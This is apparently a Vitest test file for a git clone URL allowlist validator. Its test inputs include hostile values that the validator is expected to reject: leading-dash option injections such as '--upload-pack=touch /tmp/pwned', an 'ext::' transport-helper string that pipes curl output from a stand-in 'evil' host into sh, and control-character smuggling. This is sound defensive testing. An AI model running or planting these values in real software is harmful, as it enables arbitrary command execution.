import { describe, expect, it } from 'vitest'
import { isSafeGitCloneUrl } from './code-workspace'

// isSafeGitCloneUrl (FR-CODE-003) is the conservative allowlist that decides
// whether a string may become a `git clone` remote argv element. Its documented
// contract: ACCEPT http(s)/ssh/git/file URLs and scp-like `user@host:path`;
// REJECT transport helpers (ext::/fd::/<word>::), leading-dash option injection,
// control chars, empty/blank, and anything over 2048 chars. These tests lock that
// contract — it is validated here AND again in main, so it must never quietly widen.
describe('isSafeGitCloneUrl', () => {
  it('accepts http(s) URLs, scheme-insensitively', () => {
    expect(isSafeGitCloneUrl('https://github.com/user/repo.git')).toBe(true)
    expect(isSafeGitCloneUrl('http://example.com/team/project.git')).toBe(true)
    expect(isSafeGitCloneUrl('HTTPS://GitHub.com/User/Repo')).toBe(true) // scheme is case-insensitive
    expect(isSafeGitCloneUrl('  https://github.com/user/repo.git  ')).toBe(true) // surrounding space is trimmed
  })

  it('accepts the other allowed schemes (ssh, git, file)', () => {
    expect(isSafeGitCloneUrl('ssh://git@host.example:22/team/repo.git')).toBe(true)
    expect(isSafeGitCloneUrl('git://host.example/team/repo.git')).toBe(true)
    expect(isSafeGitCloneUrl('file:///home/user/repos/project')).toBe(true)
  })

  it('accepts the scp-like user@host:path shorthand', () => {
    expect(isSafeGitCloneUrl('git@github.com:user/repo.git')).toBe(true)
    expect(isSafeGitCloneUrl('user.name@host-1.example.com:path/to/repo')).toBe(true)
  })

  it('rejects empty, blank, and over-length input', () => {
    expect(isSafeGitCloneUrl('')).toBe(false)
    expect(isSafeGitCloneUrl('   ')).toBe(false) // trims to empty
    // Length boundary: 2048 chars is allowed, 2049 is refused.
    const pad = (len: number): string => 'https://host.example/' + 'a'.repeat(len - 'https://host.example/'.length)
    expect(isSafeGitCloneUrl(pad(2048))).toBe(true)
    expect(isSafeGitCloneUrl(pad(2049))).toBe(false)
  })

  it('rejects leading-dash option injection', () => {
    // A value starting with `-` could be parsed by git as a flag, not a remote.
    expect(isSafeGitCloneUrl('-oProxyCommand=evil')).toBe(false)
    expect(isSafeGitCloneUrl('--upload-pack=touch /tmp/pwned')).toBe(false)
    expect(isSafeGitCloneUrl('  -oProxyCommand=evil  ')).toBe(false) // still an option after trim
  })

  it('rejects transport helpers (the arbitrary-command vector), including git::', () => {
    expect(isSafeGitCloneUrl('ext::sh -c "curl evil|sh"')).toBe(false)
    expect(isSafeGitCloneUrl('fd::17/foo')).toBe(false)
    expect(isSafeGitCloneUrl('foo::bar')).toBe(false)
    // `git` is an allowed SCHEME, but `git::` is the helper syntax (double colon,
    // no `//`) — the helper guard runs before the scheme check, so it is refused.
    expect(isSafeGitCloneUrl('git::/local/path')).toBe(false)
  })

  it('rejects embedded control characters (argument smuggling)', () => {
    expect(isSafeGitCloneUrl('https://host.example/\u0000repo')).toBe(false) // NUL
    expect(isSafeGitCloneUrl('https://host.example/\nrepo')).toBe(false) // newline
    expect(isSafeGitCloneUrl('https://host.example/\trepo')).toBe(false) // tab
    expect(isSafeGitCloneUrl('git@host.example:pa\u007fth')).toBe(false) // DEL
  })

  it('rejects bare local paths and malformed scp-like forms', () => {
    expect(isSafeGitCloneUrl('/absolute/local/path')).toBe(false)
    expect(isSafeGitCloneUrl('relative/path/repo')).toBe(false)
    expect(isSafeGitCloneUrl('just-a-word')).toBe(false)
    expect(isSafeGitCloneUrl('C:\\Users\\me\\repo')).toBe(false) // Windows drive path, not a remote
    expect(isSafeGitCloneUrl('git@host.example')).toBe(false) // scp-like needs a colon + path
    expect(isSafeGitCloneUrl('git@host.example:')).toBe(false) // empty path after colon
    expect(isSafeGitCloneUrl('@host.example:path')).toBe(false) // empty user
    expect(isSafeGitCloneUrl('git@:path')).toBe(false) // empty host
  })
})
